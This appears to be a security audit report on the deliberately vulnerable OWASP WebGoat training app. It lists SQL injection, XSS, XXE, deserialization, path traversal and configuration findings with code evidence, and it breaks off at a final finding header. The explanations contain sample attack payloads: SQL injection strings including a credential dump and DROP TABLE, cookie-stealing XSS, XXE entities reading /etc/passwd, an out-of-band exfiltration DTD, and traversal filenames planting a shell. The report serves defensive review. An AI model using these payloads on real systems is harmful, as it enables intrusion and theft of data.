## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input in query execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter (bound at line 44) is concatenated directly into the SQL statement and executed with `Statement.executeQuery()` — no parameterized statement (`PreparedStatement`) or input sanitization is used. An attacker can close the string literal and inject arbitrary SQL, e.g. `Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --`, to extract data from other tables (here, user credentials/cookies from `user_system_data`), or use boolean/error-based techniques via the SQL error messages returned in the response (lines 59, 90 echo `sqle.getMessage()` and the full query back to the client). The `unionQueryChecker` regex (line 65) is only used to pick a success message and does not block anything, so it provides no mitigation.

**Note**: This is the `SqlInjectionAdvanced/attack6a` lesson endpoint of the WebGoat training application, so the injection is intentional by design and scoped to a deliberately vulnerable lesson database. It is still reported because it is a real, exploitable injection sink in the code as written; in any non-training codebase this would require remediation via `PreparedStatement` with a bound parameter, e.g. `SELECT * FROM user_data WHERE last_name = ?`.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in LIKE query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-supplied request parameter `action_string` is directly concatenated into the SQL statement and executed with a plain `Statement`. An attacker can terminate the string literal and append arbitrary SQL (e.g., `' OR '1'='1' --` to dump all rows, or `'; DROP TABLE access_log; --` — which this lesson explicitly allows, since deleting the table yields the "success" path). Because the endpoint renders result data and error messages back to the client, the injection also enables full data exfiltration from the HSQLDB backend and destruction of database objects. A `PreparedStatement` with a bound parameter (with wildcards handled in the parameter value) would prevent this.

### [MEDIUM] Reflected XSS through unsanitized exception message in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78-82` (also lines 90-92)
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "<span class='feedback-negative'>"
            + e.getMessage()
            + "</span><br>"
            + output.toString())
    .build();
```
- **Explanation**: Raw database/exception messages are concatenated into HTML markup returned to the client without HTML encoding. Many databases (including HSQLDB, used here) echo parts of the offending statement in `SQLException.getMessage()`, so an attacker who submits a payload such as `x' <img src=x onerror=alert(1)> --` can get their markup embedded in the response and execute script in the victim's browser session (session theft/defacement of the lesson UI). The same pattern exists in the outer catch block at line 91. The message should be HTML-encoded (or omitted) before inclusion in output.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [CRITICAL] SQL Injection via concatenated `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although `login_count` is safely bound as a parameter and even parsed as an integer, `accountName` (the user-controlled `userid` request parameter) is concatenated directly into the SQL statement before it is prepared. An attacker can submit `userid=1 OR 1=1` (or use UNION/stacked-error techniques depending on the DB) to dump arbitrary rows from `user_data` — the endpoint executes the attacker-controlled query and returns the result set contents (`output.toString()`) and verbose SQL error messages (`sqle.getMessage()`) back to the client, making data exfiltration trivial. The PreparedStatement provides no protection here because the injection happens during string construction, before parameterization. Impact: full read access to the `user_data` table (and potentially other data via UNION injection), which in a real application would mean exposure of credentials and PII.

### [MEDIUM] Reflected XSS via unescaped user input in error/success output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:58-61`
- **CWE**: CWE-79
- **Evidence**:
```java
"Could not parse: "
    + login_count
    + " to a number"
    + "<br> Your query was: "
    + queryString.replace("?", login_count))
```
- **Explanation**: The raw user-supplied `login_count` and `userid` values are reflected back unescaped into HTML output strings (also at lines 82, 90, 97, 104, 114). An attacker can craft a link with e.g. `login_count=<img src=x onerror=alert(document.cookie)>`, and when the victim's browser renders the response, the payload executes in the application's origin, enabling session/cookie theft or actions on behalf of the victim. All user input echoed into output should be HTML-escaped or rendered as plain text by the client.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection in employee query built from request parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: Both `name` and `auth_tan` come directly from the HTTP request (`@RequestParam`) and are concatenated into the SQL string, which is executed with a plain `Statement` and no parameterization. An attacker can submit e.g. `name=Smith'--` or `name=' OR '1'='1' AND '1'='1` to break out of the string literal, bypass authentication checks, and dump arbitrary rows (or, depending on the DB driver's stacked-query support, execute additional statements). This is a full confidentiality/integrity breach of the underlying database.

### [MEDIUM] Reflected XSS through unsanitized SQL results and exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:66-119`
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
...
output.append(generateTable(results));
...
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: Query results (and the raw SQL exception message, which can echo attacker-controlled input from the injected query) are concatenated into HTML without any output encoding and returned in the `AttackResult` output, which is rendered by the frontend. Because the query itself is injectable, an attacker can make the database return attacker-chosen strings (e.g. via UNION SELECT with `<img src=x onerror=alert(document.cookie)>`), which are then reflected unencoded into the page, executing script in the victim's browser session (session hijacking, CSRF on the WebGoat/user session).

### [MEDIUM] Second-order SQL injection in access log via user-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131-142`
- **CWE**: CWE-89
- **Evidence**:
```java
public static void log(Connection connection, String action) {
  action = action.replace('\'', '"');
  ...
  String logQuery =
      "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
  Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
  statement.executeUpdate(logQuery);
```
- **Explanation**: The attacker-controlled `name`/`auth_tan` values are embedded into a second, dynamically built `INSERT` executed with the same user-privileged connection. The naive `replace('\'', '"')` is a blacklist-style mitigation: it corrupts legitimate data and does not protect against SQL dialects where double quotes are identifiers/string delimiters (e.g. MySQL with `ANSI_QUOTES` off, or backslash escapes like `\"` breaking out), nor against multi-byte/encoding tricks. Failure of this write is only logged to stderr, so attackers can probe it silently. Any persistence layer reading `access_log` later also ingests tainted data (second-order injection risk). The log statement must be parameterized with `PreparedStatement`.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-65`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
SqlInjectionLesson8.log(connection, queryInjection);
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL string and executed with `Statement.execute()`, allowing arbitrary SQL injection (e.g., `name = ' OR 1=1 --`). Because the connection has `setAutoCommit(false)` and the statement is executed in a transaction, an attacker can inject `UPDATE`/`INSERT`/`DELETE` statements that are committed when the success condition is met (as the lesson intends) — modifying or destroying data in the `employees` table. Note: this endpoint is part of the WebGoat training platform, so the injection is intentional for the lesson, but the code pattern (string concatenation instead of `PreparedStatement` with parameter binding) is the vulnerability class being demonstrated and would be critical if reproduced in production code.

### [LOW] Reflected XSS via unescaped SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The raw `SQLException.getMessage()` is concatenated into HTML output without encoding. Since the injected query (built from the attacker-controlled `name`/`auth_tan` parameters) is echoed back verbatim in HSQLDB syntax-error messages, an attacker can craft input such as `name = <script>alert(1)</script>` so the resulting SQL error message contains attacker-controlled HTML/JavaScript, which is then rendered in the victim's browser when the response output is displayed. Output should be HTML-encoded before being placed in the response.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization of user-controlled XML via XStream (CVE-2013-7285-style RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The raw, attacker-controlled request parameter `payload` is deserialized by XStream without any security configuration. No XStream security framework is initialized (no `XStream.addPermission(...)`, no `allowTypes(...)` / `denyTypes(...)`), which means XStream will happily instantiate arbitrary classes named in the XML — the default `NoTypePermission`/`BlackList`-only behavior of a bare `new XStream()` does not restrict element-to-class mapping. An attacker can POST an XML body that maps to dangerous types and achieves arbitrary code execution through well-known XStream gadget chains (e.g., `java.lang.ProcessBuilder`, `sun.swing.SwingLazyValue`/`EventHandler`, or `imageio`/JNDI-based gadgets), exactly the class of vulnerability documented as CVE-2013-7285 (which the code itself references). The only defenses in the method are cosmetic string replacements (`+`, `\r`, `\n`, `> `, ` <`) that merely normalize whitespace in the payload; they do not block or restrict deserialization of malicious types. Impact is unauthenticated-to-the-endpoint remote code execution in the application's JVM (subject to the application's authentication context).

_Note: this appears in OWASP WebGoat, where this lesson intentionally demonstrates the flaw; the vulnerability is nevertheless real and exploitable in the running application._

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unencoded user input in cart response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
...
return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
```
- **Explanation**: The request parameter `field1` is concatenated directly into an HTML string and returned to the client in the `AttackResult` output (lines 79, 84, and 89 — note the failure branch also reflects it), with no HTML/JS encoding or output sanitization. Any attacker-supplied markup in `field1` (e.g., `<img src=x onerror=alert(document.cookie)>` or `<svg onload=...>`) is executed in the browser when the response is rendered. The only "control" present is the `XSS_PATTERN` regex (lines 31–34), which is a client-recognizable denylist that only matches a literal `<script>alert(...)...</script>` / `<script>console.log(...)...</script>` wrapper and is trivially bypassed with event handlers, unclosed tags, encoding tricks, or other script contexts — so it provides no real protection. Since the endpoint is reachable via GET (`/CrossSiteScripting/attack5a`), an attacker can craft a link containing the payload and execute arbitrary JavaScript in a victim's authenticated WebGoat session (script injection / session token theft in the deployed application). While this flaw is intentional as part of the XSS lesson, in the shipped code it is a genuine reflected XSS sink; the correct fix is context-aware output encoding (e.g., OWASP Encoder `encodeForHtml`) of `field1` before building the cart response, not pattern matching on input.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in user-supplied comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary, attacker-controlled string as the request body and passes it directly to an XML parser (via `comments.parseXml(...)`). The `false` flag leaves the parser configured without hardening against external entities/DTDs (in contrast to the secured parsing used elsewhere in the lesson package), so an attacker can submit a comment containing an external entity such as:

```xml
<!DOCTYPE comment [
  <!ENTITY xxe SYSTEM "file:///<webgoatHome>/XXE/<user>/secret.txt">
]>
<comment><text>&xxe;</text></comment>
```

The parser resolves the entity, reading a local file. Combined with the lesson's own design — a secret file with random contents is written to disk per user (`createSecretFileWithRandomContents`, line 61) and a success condition based on those contents (line 74) — this allows blind, out-of-band exfiltration of the secret file (e.g., via an external entity pointing to an attacker-controlled server such as WebWolf), and more generally local file read / SSRF from the server. Depending on the parser configuration, this can expose arbitrary files readable by the application process (configuration files, credentials) or be used for internal network requests.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in user-supplied XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-82`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The method unmarshals raw, attacker-controlled XML. Hardening of the `XMLInputFactory` (disabling external DTDs/schemas) is applied only when the `securityEnabled` flag is `true`; when it is `false` the parser is left with default settings, so external entities and external DTDs are fully resolved. An attacker who can reach a code path invoking `parseXml` with `securityEnabled == false` can submit a document such as `<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>` to read arbitrary local files, or use `http://` entity targets for SSRF/internal network probing. Note also that even in the "secure" branch `XMLInputFactory.SUPPORT_DTD` is not disabled, so the defense relies solely on the two `ACCESS_EXTERNAL_*` properties, which is fragile. The in-code `TODO fix me disabled for now.` confirms the mitigations are knowingly bypassed on this path.

### [LOW] Unsynchronized shared mutable state in singleton across all user sessions
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:33-34`
- **CWE**: CWE-362
- **Evidence**:
```java
  private static final Comments comments = new Comments();
  private static final Map<WebGoatUser, Comments> userComments = new HashMap<>();
```
- **Explanation**: `CommentsCache` is a singleton (`@Scope("singleton")`) serving all authenticated users, but the shared `comments` list and the per-user `userComments` `HashMap` are mutated concurrently (`addComment`, `reset`) from request threads with no synchronization. Concurrent `put`/`resize` on a `HashMap` can corrupt its internal structure (lost entries, broken lookups, or in worst-case infinite loops pegging the CPU), and concurrent `ArrayList.add` can lose comments or throw `ArrayIndexOutOfBoundsException`. Because the corrupted map is keyed by user, state corruption can make one user's private comments appear under another user's key or be lost entirely — a broken-access-control/state-confusion side effect. Using `ConcurrentHashMap` and a thread-safe list would eliminate this.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
      if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
        try {
          Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML in the request body and passes it to `comments.parseXml(commentStr, false)`. The `false` flag disables secure processing (i.e., DTDs and external entity resolution are enabled, unlike the hardened `parseXml(..., true)` variant used elsewhere in the lesson). An attacker supplies a document such as:

  ```xml
  <?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <comment><text>&xxe;</text></comment>
  ```

  The parser resolves the external entity and the file's contents are stored in `comment.getText()`, which is then added to the shared `CommentsCache` and rendered back in the comments list — giving the attacker arbitrary local file read on the server. It can also be used for internal network SSRF (`http://169.254.169.254/...`) or denial of service via entity expansion ("billion laughs"). This is exploitable by any authenticated user against the running server.

### [LOW] Stack trace of parsing exception reflected in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML (including errors thrown while resolving external entities) is converted to a full stack trace and returned in the response `output`. Internal details such as class names, library versions, file system paths, and partial results of entity resolution are disclosed to the attacker, which is useful for fingerprinting the server and refining XXE payloads (e.g., distinguishing "file not found" from "permission denied" when exfiltrating files).

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
```
The endpoint accepts an arbitrary, attacker-controlled request body (`@RequestBody String commentStr`, consumed with `consumes = ALL_VALUE`) and passes it directly into an XML parser without any entity restrictions, as demonstrated by the lesson's own solution path and the sample DTD served by the same class:
```java
<!ENTITY % file SYSTEM "file:replace-this-by-webgoat-temp-directory/XXE/secret.txt">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://replace-this-by-webwolf-base-url/landing?text=%file;'>">
%all;
```
- **Explanation**: An attacker POSTs a crafted XML document containing a DTD that declares external entities (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and references `&xxe;` in the comment text). Because the parser is not configured with a secure processing feature that disables DTDs/external entities, the entity is resolved server-side. The file content is returned in the parsed comment (which is echoed back / stored via `comments.addComment`), enabling local file read. With the external DTD served from `/xxe/sampledtd` (or an attacker-hosted DTD), parameter entities also enable out-of-band (blind) data exfiltration to an attacker-controlled server, and potentially SSRF against internal services via `http://` entity targets. Impact: disclosure of sensitive files (application config, credentials), internal network probing, and DoS via entity expansion.

### [LOW] Full stack trace leaked in HTTP response on parsing failure
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception thrown while processing the attacker-supplied XML (e.g., SAXParseException details, internal file paths in `IOException` messages, class names) is serialized verbatim into the response returned to the client. An attacker can use this to enumerate the server filesystem layout, library versions, and internal paths from failed XXE/file-read attempts, aiding further exploitation.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload allows arbitrary file write/delete outside user directory
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91-93`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory) / CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```java
try (InputStream is = multipartFile.getInputStream()) {
  var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
  Files.deleteIfExists(destinationFile);
  Files.copy(is, destinationFile);
}
```
- **Explanation**: The client-controlled original filename is used unsanitized in `Path.resolve()`. A crafted multipart request (which requires only an authenticated session) can supply a filename containing path traversal sequences such as `../../../../etc/cron.d/evil` or `../../webapps/shell.jsp`. `Path.resolve()` with an absolute or `../`-containing name escapes the per-user `fileLocation/<username>` directory, so `Files.copy()` writes attacker-controlled content to any location writable by the application process (leading to remote code execution via cron jobs, JSP/webapp deployment directories, SSH keys, startup scripts, etc.). Additionally, `Files.deleteIfExists(destinationFile)` on the attacker-supplied path lets the attacker delete arbitrary files owned by the application user before overwriting them. Since the filename is never normalized or checked against `destinationDir`, neither containment nor overwrite protection exists.

### [LOW] Server filesystem path disclosed via `/file-server-location` endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ANY_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the configured on-disk upload directory path verbatim to any authenticated client. This leaks the server's directory layout, which assists an attacker in crafting precise absolute paths when exploiting the path traversal above (e.g., determining how many `../` segments are needed to reach `/etc`, the webroot, or a cron directory), and may expose other sensitive path structure of the host.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Static resource handler serves the entire fileserver directory without per-user access control
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The whole filesystem directory configured in `webwolf.fileserver.location` is exposed as static resources under `/files/**`. Files are stored per-user beneath this directory (each user has a subdirectory for uploaded/planted files), but the resource handler performs no ownership or per-user authorization check — the `UserInterceptor` added on line 43 is a user-context interceptor, not an access-control rule bound to `/files/**`. As a result, any user (or anyone able to reach the endpoint, since the handler itself never demands authentication) can retrieve another user's uploaded files simply by requesting `/files/<other-username>/<filename>`; filenames are predictable (e.g., passwords/planted payloads used in the phishing/mail lessons). This is a broken access control / information disclosure issue: sensitive data a victim plants for one user is readable by anyone who can guess or enumerate the URL. A per-user authorization check should be enforced for `/files/**` requests instead of blindly serving the full directory tree.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored and matched in plaintext using `NoOpPasswordEncoder`
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The `NoOpPasswordEncoder` bean is wired into the `AuthenticationManagerBuilder` (via `auth.userDetailsService(userDetailsService)`), so all user passwords are compared and therefore stored without any hashing. Any database leak, backup, or SQL injection in WebWolf/WebGoat immediately exposes every user's credentials in cleartext, which is especially impactful since users may reuse passwords elsewhere. Spring itself marks this class as deprecated and for testing only. A real encoder such as `BCryptPasswordEncoder`/`DelegatingPasswordEncoder` should be used.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF is disabled for the entire application, including state-changing authenticated endpoints (any request matched by `anyRequest().authenticated()` reached via POST). Combined with cookie-based session authentication (`WEBWOLFSESSION` cookie) and form login, an attacker can craft a malicious page that triggers authenticated actions on behalf of a logged-in victim — e.g., posting to `/files` or `/requests`, or modifying data — without the victim's knowledge. Note that `/files` and `/requests` POSTs are additionally `permitAll()`, so unauthenticated cross-site POSTs are also possible.

### [MEDIUM] Unauthenticated access to uploaded files
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-862 (Missing Authorization) / CWE-200
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: All GET requests under `/files/**` (and `/fileupload/**`) are permitted without authentication. Any user can upload files to WebWolf and, since file paths/names are enumerable, any unauthenticated remote attacker can retrieve other users' uploaded files (e.g., password-reset emails, "stolen" credentials used in the lessons, sensitive documents) without any access control. Unauthenticated POSTs to `/files` also allow anyone to write data into other users' mailboxes/file stores. If wide anonymous access is not a deliberate lesson requirement, these matchers should require authentication or per-user ownership checks.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Passwords stored without hashing (plaintext credential storage)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256
- **Evidence**:
```java
  public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
  }
```
- **Explanation**: `addUser` passes the raw, user-supplied password directly into the persisted `WebWolfUser` entity without applying any password encoder (e.g. BCrypt). Anyone who gains read access to the backing database (SQL injection elsewhere, backup leak, exposed H2/DB console) obtains all user credentials in cleartext, which can be replayed against WebWolf or any other system where users reuse passwords. The password should be hashed with a strong adaptive hash (BCrypt/Argon2) before being passed to the repository.

## src/main/resources/application-webgoat.properties

### [MEDIUM] Sensitive Spring Boot Actuator endpoints (env, configprops) exposed over the web
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over HTTP. Any user who can reach the application can read the full runtime configuration: internal topology (`webgoat.url`, `webwolf.url`, database paths), user/home directories, excluded lessons, and configuration values. Combined with `management.health.show-details=always` (line 81), even the health endpoint leaks internal details to unauthenticated users. Depending on the Spring Boot version and any custom management security, this can also reveal masked-but-guessable secrets and aid further attacks (e.g., locating the HSQLDB file database path in `spring.datasource.url`). Access to these endpoints should be restricted to administrators.

### [MEDIUM] Default hardcoded keystore password and keystore shipped in the classpath
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
```
- **Explanation**: The TLS keystore password defaults to the literal string `password` and the PKCS12 keystore itself is bundled in the application classpath. Anyone with the distributed artifact (the keystore is inside the JAR/WAR) can extract the private key using the well-known default password, enabling impersonation of the server's TLS identity. A deployment that forgets to set `WEBGOAT_KEYSTORE_PASSWORD` and `WEBGOAT_KEYSTORE` silently runs with this publicly known key.

### [MEDIUM] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is disabled unless the operator explicitly sets `WEBGOAT_SSLENABLED=true`. Per the file's own comments, in Docker the server binds to `0.0.0.0` (line 46), so sessions, lesson credentials, and any OAuth flow traffic are transmitted in cleartext over the network by default, exposing them to interception.

### [LOW] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Unhandled exceptions will return full Java stack traces to every client, including anyone browsing remotely. Stack traces disclose internal class names, package structure, library versions, file system paths (e.g., `${user.home}/.webgoat-...`), and sometimes sensitive data caught in exception messages — valuable reconnaissance information for an attacker. This should never be `always` in a deployed configuration.

### [LOW] Hardcoded default OAuth client credentials placeholder shipped as active defaults
- **File**: `src/main/resources/application-webgoat.properties:84`
- **CWE**: CWE-798
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The OAuth2 GitHub client is enabled with literal placeholder credentials (`dummy`/`dummy`) as defaults. If the environment variables are not set, the OAuth client starts with non-functional credentials rather than being disabled, and the pattern encourages real secrets to be placed in environment files rather than a secret manager. Additionally, a real client secret set via `WEBGOAT_OAUTH_CLIENTSECRET` becomes readable through the exposed `env`/`configprops` actuator endpoints (see the actuator finding), compounding the leak.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `JWT/refresh/login` endpoint is hardcoded in JavaScript that is served to every browser. Anyone who views the page source (or fetches the static JS asset) learns a valid username/password pair and can authenticate directly against the endpoint, bypassing any intended login UI. Secrets must never be embedded in client-side code; credentials belong server-side and should never be shipped to the client.

### [MEDIUM] Session tokens stored in localStorage, exposed to XSS
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is readable by any JavaScript running in the origin. A single XSS vulnerability anywhere on the page allows an attacker to exfiltrate both tokens (`localStorage.getItem('refresh_token')`), enabling session hijacking that survives page reloads and, with the refresh token, minting new access tokens after the original one expires. The code itself even acknowledges the sensitive nature of these tokens (line 19 comments on keeping them out of access logs) yet still stores them in the most exposed client-side storage available. Tokens should be kept in memory and refresh tokens in `HttpOnly`, `Secure`, `SameSite` cookies.

### [LOW] Refresh-token rotation writes undefined variables and is effectively dead code
